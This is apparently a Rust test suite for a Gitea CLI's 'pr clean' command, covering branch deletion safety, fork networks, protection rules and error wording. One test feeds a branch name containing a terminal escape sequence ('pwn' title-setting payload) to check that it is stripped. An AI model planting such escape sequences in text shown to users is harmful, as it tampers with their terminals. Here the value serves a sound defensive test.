    /// Bug this prevents: git refusing the switch to the base over files it would overwrite
    /// *and* files it would remove, reported as the first kind alone, so moving those aside met
    /// the second refusal. Both are named.
    #[tokio::test]
    async fn files_to_overwrite_and_to_remove_are_both_named() {
        let git = merged_checkout()
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD)
            .with_in_the_way(&["config/local.toml"])
            .with_removed_in_the_way(&["notes/draft.md"]);
        let fake = server();
        let e = clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap_err();
        let said = gitea_core::error::render::render(&e, gitea_core::error::render::Color::Never);
        assert!(
            said.contains(
                "overwrite 1 untracked or ignored file you have locally: config/local.toml"
            ),
            "{said}"
        );
        assert!(
            said.contains("remove 1 untracked file you have locally: notes/draft.md"),
            "{said}"
        );
        assert!(said.contains("move them aside"), "{said}");
        assert!(!deleted(&git, "topic"));
    }

    /// The base's fast-forward refused for a file in the way says so, rather than "`git pull`
    /// it", which would refuse the same way.
    #[test]
    fn a_fast_forward_refused_for_files_names_them() {
        let advertised = || {
            FakeGit::repo()
                .with_advertised("refs/heads/main", "basetip")
                .with_rev("basetip^{commit}")
        };
        let git = advertised().with_in_the_way(&["local.toml"]);
        assert_eq!(
            cleanup::fast_forward(&git, "main", "origin").unwrap(),
            cleanup::FastForward::InTheWay(Blocked {
                overwrite: vec!["local.toml".to_owned()],
                ..Blocked::default()
            })
        );
        let diverged = advertised().with_diverged_branch();
        assert_eq!(
            cleanup::fast_forward(&diverged, "main", "origin").unwrap(),
            cleanup::FastForward::Failed
        );
        assert_eq!(
            cleanup::fast_forward(&advertised(), "main", "origin").unwrap(),
            cleanup::FastForward::Done
        );
        // Untracked files the fast-forward would remove are named, as removed.
        let removes = advertised().with_removed_in_the_way(&["f"]);
        assert_eq!(
            cleanup::fast_forward(&removes, "main", "origin").unwrap(),
            cleanup::FastForward::InTheWay(Blocked {
                remove: vec!["f".to_owned()],
                ..Blocked::default()
            })
        );
        // Bug this prevents: a directory the fast-forward would replace with a file, refused
        // over the files in it, taken for a fast-forward that failed: named, as in the way.
        let emptied = advertised().with_emptied_in_the_way(&["a"]);
        assert_eq!(
            cleanup::fast_forward(&emptied, "main", "origin").unwrap(),
            cleanup::FastForward::InTheWay(Blocked {
                dirs: vec!["a/".to_owned()],
                ..Blocked::default()
            })
        );
        // The remote has no such branch any more: nothing to fast-forward to.
        assert_eq!(
            cleanup::fast_forward(&FakeGit::repo(), "main", "origin").unwrap(),
            cleanup::FastForward::Failed
        );
        // Bug this prevents: with `merge.autoStash`, a fast-forward whose stashed changes came
        // back as conflicts reported as done. It says so, naming them.
        let clashed = advertised().with_status("UU f.txt");
        match cleanup::fast_forward(&clashed, "main", "origin").unwrap() {
            cleanup::FastForward::Conflicts(said) => {
                assert!(said.contains("now conflicts in f.txt"), "{said}");
                // Bug this prevents: the conflicts said only by the error at the very end, which
                // a later failure (the server's branch, a fork remote) replaced. A warning says
                // them at once: the files, where the changes are, and how to have them back.
                let warned = conflicts_warning("main", &said);
                assert!(warned.starts_with("warning: switched to main, but"), "{warned}");
                assert!(warned.contains("f.txt") && warned.contains("git stash list"), "{warned}");
                assert!(warned.contains("git stash pop"), "{warned}");
            }
            other => panic!("{other:?}"),
        }
        // Bug this prevents: git failing to say whether anything is in conflict (an index it
        // cannot read) reported as conflicts, its error text for their names, or as a
        // fast-forward that failed, though the branch moved. It moved, unchecked.
        // Bug this prevents: Ctrl-C during the check said as unchecked (exit 1, cleaning on).
        let e = cleanup::fast_forward(&advertised().with_cancelled_status(), "main", "origin")
            .expect_err("cancelled");
        assert!(matches!(e.kind(), ErrorKind::Cancelled), "{e:?}");
        let unreadable = advertised().with_failing_status();
        match cleanup::fast_forward(&unreadable, "main", "origin").unwrap() {
            cleanup::FastForward::Unchecked(why) => {
                assert!(why.contains("unable to read the index"), "{why}");
            }
            other => panic!("{other:?}"),
        }
    }

    #[tokio::test]
    async fn a_forks_branch_is_left_on_the_server() {
        let git = merged_checkout()
            .with_local_branch("pr/7", HEAD, None)
            .with_ancestor("refs/heads/pr/7", HEAD);
        let fake = server();
        clean(&git, &fake, &found("alice/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(deleted(&git, "pr/7"), "the local copy is ours");
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty(), "the fork's branch is not");
    }

    #[tokio::test]
    async fn an_unused_fork_remote_gea_added_is_removed() {
        let git = merged_checkout()
            .with_remote("alice", "https://git.example.com/alice/r.git")
            .with_config("remote.alice.gea-created", "true")
            .with_local_branch("main", "111", Some("origin"));
        clean(&git, &server(), &found("alice/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(git.action_starting_with(&["remote", "remove", "alice"]).is_some());
    }

    #[tokio::test]
    async fn an_unused_fork_remote_the_user_added_is_kept() {
        let git = merged_checkout()
            .with_remote("alice", "https://git.example.com/alice/r.git")
            .with_local_branch("main", "111", Some("origin"));
        clean(&git, &server(), &found("alice/r", "closed"), Match::HeadSha).await.unwrap();
        assert!(git.action_starting_with(&["remote", "remove"]).is_none());
    }

    #[tokio::test]
    async fn an_open_pr_is_refused() {
        let git = merged_checkout();
        let fake = server();
        let err = clean(&git, &fake, &found("o/r", "open"), Match::HeadSha).await.unwrap_err();
        assert_eq!(err.exit_code(), 2);
        assert!(err.to_string().contains("still open"), "{err}");
        assert_eq!(fake.call_count(), 0);
    }

    /// A draft is an open pull request too: neither its local branch nor its head is touched.
    #[tokio::test]
    async fn an_open_draft_is_refused() {
        let git = merged_checkout()
            .with_local_branch("topic", HEAD, None)
            .with_ancestor("refs/heads/topic", HEAD);
        let mut draft = found("o/r", "open");
        draft.pr.draft = true;
        let fake = server();
        let err = clean(&git, &fake, &draft, Match::HeadSha).await.unwrap_err();
        assert_eq!(err.exit_code(), 2);
        assert!(err.to_string().contains("still open"), "{err}");
        assert!(!deleted(&git, "topic"));
        assert_eq!(fake.call_count(), 0);
    }

    /// Bug this prevents: deleting the head branch of #7 closing #8, which is based on it (Gitea
    /// retargets a stacked pull request only when it deletes the branch itself, on merge), and
    /// #10, which has the same head; a fork's namesake head (#11) does not count.
    #[tokio::test]
    async fn a_head_branch_other_open_pull_requests_use_is_kept() {
        let open = r#"[{"number":8,"base":{"ref":"topic"}},{"number":9,"base":{"ref":"main"}},
            {"number":10,"head":{"ref":"topic","repo":{"full_name":"o/r"}},"base":{"ref":"rel"}},
            {"number":11,"head":{"ref":"topic","repo":{"full_name":"alice/r"}},"base":{"ref":"rel"}}]"#;
        let fake = stacked_on(HEAD, open);
        let err = clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha)
            .await
            .unwrap_err();
        assert_eq!(err.exit_code(), 1);
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("#8 (based on it), #10 (its head) use it"), "{said}");
        assert!(
            said.contains("`gea pr edit 8 --base BASE --host git.example.com -R o/r`"),
            "the retarget command names #8 and reaches this repository: {said}"
        );
        testing::assert_pasteable(&said);
        assert!(said.contains("merge or close the ones whose head it is"), "{said}");
        for other in ["#9", "#11"] {
            assert!(!said.contains(other), "{other} does not use it: {said}");
        }
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty(), "nothing deleted");
        let asked = testing::calls(&fake, "GET", PULLS);
        assert_eq!(asked[0].query_param("state"), Some("open"));
    }

    /// Bug this prevents: `pr clean` deleting the head branch of a pull request reopened after it
    /// was read as merged or closed, which made Gitea close it again. The open pull requests are
    /// read again right before the delete; found among them, it keeps its branch, here and on
    /// the server, and the refusal says it was reopened.
    #[tokio::test]
    async fn a_pull_request_reopened_meanwhile_keeps_its_branch() {
        let open = r#"[{"number":7,"head":{"ref":"topic","repo":{"full_name":"o/r"}},"base":{"ref":"main"}}]"#;
        let git =
            merged_checkout().with_rev("refs/heads/topic").with_ancestor("refs/heads/topic", HEAD);
        let fake = stacked_on(HEAD, open);
        let err =
            clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.expect_err("reopened");
        assert_eq!(err.exit_code(), 1);
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("#7 (reopened since: its head again)"), "{said}");
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty(), "nothing deleted");
        assert!(!deleted(&git, "topic"), "{:?}", git.command_lines());
    }

    /// Bug this prevents: `pr clean` deleting the local branch, which is the open #10's too,
    /// before finding that the server branch has to stay. Nothing local is touched.
    #[tokio::test]
    async fn a_head_branch_in_use_keeps_the_local_branch_too() {
        let open = r#"[{"number":10,"head":{"ref":"topic","repo":{"full_name":"o/r"}},"base":{"ref":"rel"}}]"#;
        let git = merged_checkout()
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD);
        let fake = stacked_on(HEAD, open);
        let err = clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap_err();
        assert_eq!(err.exit_code(), 1);
        assert!(!deleted(&git, "topic"), "{:?}", git.command_lines());
        assert!(git.action_starting_with(&["checkout"]).is_none(), "{:?}", git.command_lines());
    }

    /// A fork's head branch can be the head of an open pull request into the repository it is a
    /// fork of; Gitea closes that one too when the branch goes.
    #[tokio::test]
    async fn a_head_branch_an_open_pull_request_in_the_parent_uses_is_kept() {
        let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, |c| {
            testing::paged(c, "[]")
        });
        let fake = testing::on(
            fake,
            "GET",
            REPO,
            Canned::json(200, r#"{"full_name":"o/r","parent":{"full_name":"up/r"}}"#),
        );
        let theirs = r#"[{"number":30,"head":{"ref":"topic","repo":{"full_name":"o/r"}},"base":{"ref":"main"}},
            {"number":31,"head":{"ref":"topic","repo":{"full_name":"up/r"}},"base":{"ref":"main"}}]"#;
        let fake = testing::on_fn(fake, "GET", "/api/v1/repos/up/r/pulls", move |c| {
            testing::paged(c, theirs)
        });
        let fake = Arc::new(in_a_network(fake, testing::one_page(r#"[{"full_name":"o/r"}]"#)));
        let err = clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha)
            .await
            .unwrap_err();
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("up/r#30 (its head) uses it"), "{said}");
        assert!(!said.contains("retarget"), "a head use is not retargeted: {said}");
        assert!(!said.contains("#31"), "up/r's own topic is another branch: {said}");
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty());
    }

    /// `fake` with `o/r`'s parent `up/r` readable, its forks answered by `forks`, and the head
    /// branch `topic` there to read and delete.
    fn in_a_network(
        fake: gitea_core::http::FakeTransport,
        forks: Canned,
    ) -> gitea_core::http::FakeTransport {
        let root = Canned::json(200, r#"{"full_name":"up/r","forks_count":2}"#);
        let fake = testing::on(fake, "GET", "/api/v1/repos/up/r", root);
        let fake = testing::on(fake, "GET", "/api/v1/repos/up/r/forks", forks);
        let branch = format!(r#"{{"name":"topic","commit":{{"id":"{HEAD}"}}}}"#);
        let fake = testing::on(fake, "GET", BRANCH, Canned::json(200, branch));
        testing::on(fake, "DELETE", BRANCH, testing::empty())
    }

    /// Bug this prevents: `pr clean` deleting a head branch that an open pull request into a
    /// sibling fork comes from, which Gitea closes with it: only the parent was read.
    #[tokio::test]
    async fn a_head_branch_a_sibling_fork_uses_is_kept() {
        let base = || {
            let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, |c| {
                testing::paged(c, "[]")
            });
            let repo = r#"{"full_name":"o/r","parent":{"full_name":"up/r"}}"#;
            let fake = testing::on(fake, "GET", REPO, Canned::json(200, repo));
            testing::on_fn(fake, "GET", "/api/v1/repos/up/r/pulls", |c| testing::paged(c, "[]"))
        };
        let siblings = || testing::one_page(r#"[{"full_name":"o/r"},{"full_name":"o2/r"}]"#);
        let theirs = r#"[{"number":40,"head":{"ref":"topic","repo":{"full_name":"o/r"}},"base":{"ref":"main"}}]"#;
        let used = testing::on_fn(base(), "GET", "/api/v1/repos/o2/r/pulls", move |c| {
            testing::paged(c, theirs)
        });
        for (fake, said) in [(in_a_network(used, siblings()), "o2/r#40 (its head) uses it")] {
            let fake = Arc::new(fake);
            let err = clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha)
                .await
                .unwrap_err();
            let shown =
                gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
            assert!(shown.contains(said), "{said}: {shown}");
            assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty(), "{said}");
        }
    }

    /// Bug this prevents: `pr clean` refusing for ever in a fork whose sibling has pull requests
    /// switched off, or that cannot be read, or in a fork of an upstream with more forks than gea
    /// reads. A `404` from a sibling's pull requests is none; the rest are a warning. Only a pull
    /// request found keeps the branch.
    #[tokio::test]
    async fn only_a_pull_request_found_elsewhere_keeps_the_branch() {
        let base = || {
            let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, |c| {
                testing::paged(c, "[]")
            });
            let repo = r#"{"full_name":"o/r","parent":{"full_name":"up/r"}}"#;
            let fake = testing::on(fake, "GET", REPO, Canned::json(200, repo));
            testing::on_fn(fake, "GET", "/api/v1/repos/up/r/pulls", |c| testing::paged(c, "[]"))
        };
        let off = testing::on(
            base(),
            "GET",
            "/api/v1/repos/o2/r/pulls",
            Canned::json(404, r#"{"message":"not found","url":"https://forge.test/api/swagger"}"#),
        );
        let off =
            in_a_network(off, testing::one_page(r#"[{"full_name":"o/r"},{"full_name":"o2/r"}]"#));
        let many: Vec<String> = (0..=crate::cmd::pr::state::NETWORK_REPOS)
            .map(|i| format!(r#"{{"full_name":"f{i}/r"}}"#))
            .collect();
        let crowded = in_a_network(base(), testing::one_page(&format!("[{}]", many.join(","))));
        let unread = testing::on(
            base(),
            "GET",
            "/api/v1/repos/o2/r/pulls",
            Canned::json(500, r#"{"message":"boom"}"#),
        );
        let unread = in_a_network(
            unread,
            testing::one_page(r#"[{"full_name":"o/r"},{"full_name":"o2/r"}]"#),
        );
        for fake in [off, crowded, unread] {
            let fake = Arc::new(fake);
            clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha)
                .await
                .unwrap();
            assert_eq!(testing::calls(&fake, "DELETE", BRANCH).len(), 1);
        }
    }

    /// Bug this prevents: `pr clean` deleting a head branch when the parent's open pull
    /// requests, the likely place for one from it, could not be read. That refuses, as this
    /// repository's own unread do.
    #[tokio::test]
    async fn a_parent_whose_pull_requests_cannot_be_read_keeps_the_branch() {
        let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, |c| {
            testing::paged(c, "[]")
        });
        let repo = r#"{"full_name":"o/r","parent":{"full_name":"up/r"}}"#;
        let fake = testing::on(fake, "GET", REPO, Canned::json(200, repo));
        let fake = testing::on(
            fake,
            "GET",
            "/api/v1/repos/up/r/pulls",
            Canned::json(500, r#"{"message":"boom"}"#),
        );
        let fake = Arc::new(in_a_network(fake, testing::one_page(r#"[{"full_name":"o/r"}]"#)));
        let e = clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha)
            .await
            .unwrap_err();
        assert_eq!(e.exit_code(), 1, "{e}");
        let said = gitea_core::error::render::render(&e, gitea_core::error::render::Color::Never);
        assert!(said.contains("kept branch topic"), "{said}");
        assert!(said.contains("the open pull requests of up/r could not be read"), "{said}");
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty());
    }

    /// A parent whose name cannot be read refuses with exit 1 too, naming what was not read,
    /// not as a usage error.
    #[tokio::test]
    async fn a_parent_that_cannot_be_named_refuses_with_the_state() {
        let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, |c| {
            testing::paged(c, "[]")
        });
        let repo = r#"{"full_name":"o/r","fork":true,"parent":{"full_name":"no-slash"}}"#;
        let fake = testing::on(fake, "GET", REPO, Canned::json(200, repo));
        let branch = format!(r#"{{"name":"topic","commit":{{"id":"{HEAD}"}}}}"#);
        let fake = Arc::new(testing::on(fake, "GET", BRANCH, Canned::json(200, branch)));
        let e = clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha)
            .await
            .unwrap_err();
        assert_eq!(e.exit_code(), 1, "{e}");
        let said = gitea_core::error::render::render(&e, gitea_core::error::render::Color::Never);
        assert!(said.contains("could not be named"), "{said}");
    }

    /// `pr clean` inspects the server branch twice (before its local steps, and at the
    /// delete); the fork network is walked once, its answer kept for the second.
    #[tokio::test]
    async fn the_fork_network_is_walked_once() {
        let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, |c| {
            testing::paged(c, "[]")
        });
        let repo = r#"{"full_name":"o/r","parent":{"full_name":"up/r"}}"#;
        let fake = testing::on(fake, "GET", REPO, Canned::json(200, repo));
        let fake =
            testing::on_fn(fake, "GET", "/api/v1/repos/up/r/pulls", |c| testing::paged(c, "[]"));
        let fake = Arc::new(in_a_network(fake, testing::one_page(r#"[{"full_name":"o/r"}]"#)));
        clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha).await.unwrap();
        assert_eq!(testing::calls(&fake, "DELETE", BRANCH).len(), 1);
        assert_eq!(testing::calls(&fake, "GET", "/api/v1/repos/up/r/forks").len(), 1);
        assert_eq!(testing::calls(&fake, "GET", "/api/v1/repos/up/r").len(), 1);
    }

    /// Bug this prevents: a pull request from the branch opened in the parent while `pr clean`
    /// ran its local steps, missed because the second inspection took the first's answer. The
    /// parents' open pull requests are read again at the delete; the siblings are not.
    #[tokio::test]
    async fn a_pull_request_opened_in_the_parent_meanwhile_keeps_the_branch() {
        let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, |c| {
            testing::paged(c, "[]")
        });
        let repo = r#"{"full_name":"o/r","parent":{"full_name":"up/r"}}"#;
        let fake = testing::on(fake, "GET", REPO, Canned::json(200, repo));
        let reads = std::sync::atomic::AtomicUsize::new(0);
        let opened = r#"[{"number":30,"head":{"ref":"topic","repo":{"full_name":"o/r"}},"base":{"ref":"main"}}]"#;
        let fake = testing::on_fn(fake, "GET", "/api/v1/repos/up/r/pulls", move |c| {
            if c.query_param("page").is_some_and(|p| p != "1") {
                return testing::paged(c, "[]");
            }
            let n = reads.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            testing::paged(c, if n == 0 { "[]" } else { opened })
        });
        let fake = Arc::new(in_a_network(fake, testing::one_page(r#"[{"full_name":"o/r"}]"#)));
        let err = clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha)
            .await
            .unwrap_err();
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("up/r#30"), "{said}");
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty());
        assert_eq!(testing::calls(&fake, "GET", "/api/v1/repos/up/r/forks").len(), 1);
    }

    /// A protection rule covers the head: Gitea refuses the delete, so the server branch stays
    /// with a note naming the rule's listing, and the local branch is still cleaned up.
    #[tokio::test]
    async fn a_rule_protected_head_is_kept_on_the_server_only() {
        let git = merged_checkout()
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD);
        let branch = format!(r#"{{"name":"topic","protected":true,"commit":{{"id":"{HEAD}"}}}}"#);
        let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, |c| {
            testing::paged(c, "[]")
        });
        let fake = testing::on(fake, "GET", REPO, Canned::json(200, r#"{"full_name":"o/r"}"#));
        let fake = testing::on(fake, "GET", BRANCH, Canned::json(200, branch));
        let fake = Arc::new(testing::on(fake, "DELETE", BRANCH, testing::empty()));
        clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap();
        assert!(deleted(&git, "topic"), "the local branch is not the rule's");
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty());
        let host = HostKey::parse("git.example.com").unwrap();
        let said = cleanup::rule_protected("topic", &host, &RepoSlug::new("o", "r"));
        assert!(said.contains("gea branch view topic --host git.example.com -R o/r"), "{said}");
    }

    /// git-flow: a protected `develop` that open pull requests are based on is still refused
    /// whole; the protection rule must not hide that the local `develop` is in use.
    #[tokio::test]
    async fn a_rule_protected_head_in_use_keeps_everything() {
        let git = merged_checkout()
            .with_branch("topic")
            .with_rev("refs/heads/topic")
            .with_ancestor("refs/heads/topic", HEAD);
        let open = r#"[{"number":8,"base":{"ref":"topic"}}]"#;
        let fake = testing::on_fn(frozen_at(testing::transport(), HEAD), "GET", PULLS, move |c| {
            testing::paged(c, open)
        });
        let fake = testing::on(fake, "GET", REPO, Canned::json(200, r#"{"full_name":"o/r"}"#));
        let branch = format!(r#"{{"name":"topic","protected":true,"commit":{{"id":"{HEAD}"}}}}"#);
        let fake = Arc::new(testing::on(fake, "GET", BRANCH, Canned::json(200, branch)));
        let err = clean(&git, &fake, &found("o/r", "closed"), Match::Name).await.unwrap_err();
        assert_eq!(err.exit_code(), 1);
        assert!(!deleted(&git, "topic"), "{:?}", git.command_lines());
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("protection rule"), "{said}");
        assert!(!said.contains("retarget"), "retargeting would not free it: {said}");
    }

    /// Two pull requests from one fork branch: cleaning the closed one leaves the local branch
    /// and the fork remote, which the open one still needs.
    #[tokio::test]
    async fn a_fork_branch_another_open_pull_request_comes_from_is_kept_locally() {
        let open = r#"[{"number":10,"head":{"ref":"topic","repo":{"full_name":"alice/r"}},"base":{"ref":"rel"}}]"#;
        let git = merged_checkout()
            .with_local_branch("pr/7", HEAD, None)
            .with_ancestor("refs/heads/pr/7", HEAD);
        let fake = stacked_on(HEAD, open);
        let err =
            clean(&git, &fake, &found("alice/r", "closed"), Match::HeadSha).await.unwrap_err();
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("#10 comes from the same fork branch"), "{said}");
        assert!(!deleted(&git, "pr/7"));
        // With no local branch to take, there is nothing to keep, and nothing to refuse.
        clean(&merged_checkout(), &fake, &found("alice/r", "closed"), Match::Name).await.unwrap();
    }

    /// A branch name is the author's text: an escape sequence in it reaches the error defanged.
    #[test]
    fn hostile_branch_names_are_defanged() {
        let err = kept("x\u{1b}]0;pwn\u{7}", &KeptBecause::Unpushed, 7, None);
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(!said.contains('\u{1b}'), "{said:?}");
    }

    /// Somebody pushed to the head branch after the merge: the branch on the server is kept,
    /// and the error names the commits that would have been lost.
    #[tokio::test]
    async fn a_head_branch_that_moved_is_kept_on_the_server() {
        let later = "def0000000000000000000000000000000000000";
        let fake = server_at(later);
        let err = clean(&merged_checkout(), &fake, &found("o/r", "closed"), Match::HeadSha)
            .await
            .unwrap_err();
        assert_eq!(err.exit_code(), 1);
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("def0000 late fix"), "{said}");
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty(), "nothing deleted");
    }

    /// Bug this prevents: commits pushed to the head branch after the merge deleted with it,
    /// because Gitea moves the pull request's `head.sha` along with the branch, so comparing the
    /// branch with it never saw a move. The branch is compared with `refs/pull/7/head`, which
    /// stays where the pull request was merged, and so is the local branch.
    #[tokio::test]
    async fn commits_pushed_after_the_merge_are_seen_though_head_sha_follows_them() {
        let later = "def0000000000000000000000000000000000000";
        let fake = server_at(later);
        let mut followed = found("o/r", "closed");
        if let Some(head) = followed.pr.head.as_mut() {
            head.sha = later.to_owned();
        }
        let git =
            merged_checkout().with_local_branch("topic", later, None).with_rev("refs/heads/topic");
        let err = clean(&git, &fake, &followed, Match::Name).await.unwrap_err();
        let said = gitea_core::error::render::render(&err, gitea_core::error::render::Color::Never);
        assert!(said.contains("def0000 late fix"), "{said}");
        assert!(testing::calls(&fake, "DELETE", BRANCH).is_empty(), "nothing deleted");
        assert!(!deleted(&git, "topic"), "nor the local branch");
    }

    /// git-flow: `develop` → `main`, with `develop` the default branch. Neither the local
    /// `develop` nor the server's is ever deleted.
    #[tokio::test]
    async fn git_flows_develop_is_never_deleted() {
        let mut flow = found("o/r", "closed");
        if let Some(head) = flow.pr.head.as_mut() {
            head.r#ref = "develop".to_owned();
        }
        if let Some(base) = flow.pr.base.as_mut() {
            base.repo =
                Some(Repository { default_branch: "develop".to_owned(), ..Repository::default() });
        }
        let git = merged_checkout()
            .with_local_branch("develop", HEAD, Some("origin"))
            .with_rev("refs/heads/develop")
            .with_ancestor("refs/heads/develop", HEAD);
        let fake = Arc::new(frozen_at(testing::transport(), HEAD));
        clean(&git, &fake, &flow, Match::HeadSha).await.unwrap();
        assert!(!deleted(&git, "develop"), "the local default branch stays");
        let develop = "/api/v1/repos/o/r/branches/develop";
        assert!(
            fake.calls_to(&testing::method("GET"), develop).is_empty(),
            "the server's default branch is not even read"
        );
        assert!(fake.calls_to(&testing::method("DELETE"), develop).is_empty());
    }
}
